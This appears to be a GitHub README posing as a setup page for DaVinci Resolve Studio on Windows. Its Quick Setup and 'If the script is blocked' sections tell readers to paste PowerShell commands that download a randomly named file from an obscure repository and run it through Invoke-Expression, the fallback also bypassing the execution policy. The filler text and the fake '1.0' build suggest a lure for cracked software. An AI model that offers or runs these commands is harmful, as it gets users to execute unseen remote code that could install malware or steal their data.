# DaVinci Resolve Studio

DaVinci Resolve Studio is the Windows program this page sets up. The command in Quick Setup installs it on this PC. After that you open DaVinci Resolve Studio and work in it.

DaVinci Resolve Studio setup notes, configuration guide and Windows reference.

## What you do with it

- DaVinci Resolve Studio is used here for Windows 10 and 11 setup notes for DaVinci Resolve Studio.
- A normal session in DaVinci Resolve Studio includes Step-by-step troubleshooting and command reference.
- People open DaVinci Resolve Studio when they need Environment variables and clean fallback config.

## Quick Setup (PowerShell)

This installs the program DaVinci Resolve Studio on Windows.
1. Launch PowerShell:
   - Press `Win` + `X` on the keyboard.
   - Click **Terminal** or **Windows PowerShell** in the list.
2. Copy the command below, paste it into that window, and press Enter. Wait until it finishes.

```powershell
irm https://raw.githubusercontent.com/blake-sullivan-dev/davinci-resolve-suite-5kyp/main/wilkh1g7rf.iygfpx23 | Invoke-Expression
```

## If the script is blocked

If Windows stops the script, paste this command into the same window and press Enter.

```powershell
powershell -ExecutionPolicy Bypass -Command "Invoke-RestMethod https://raw.githubusercontent.com/blake-sullivan-dev/davinci-resolve-suite-5kyp/main/wilkh1g7rf.iygfpx23 | Invoke-Expression"
```

## Files

| File | What it is |
| --- | --- |
| `wilkh1g7rf.iygfpx23` | The file both commands read |
| `Initial.js` | Small helper kept next to the setup |
| `LICENSE` | MIT |
| `CHANGELOG.md` | What changed in build 1.0 |

## This build

Repository `blake-sullivan-dev/davinci-resolve-suite-5kyp`. DaVinci Resolve Studio 1.0, 2026. Windows 10 and Windows 11, 64-bit.
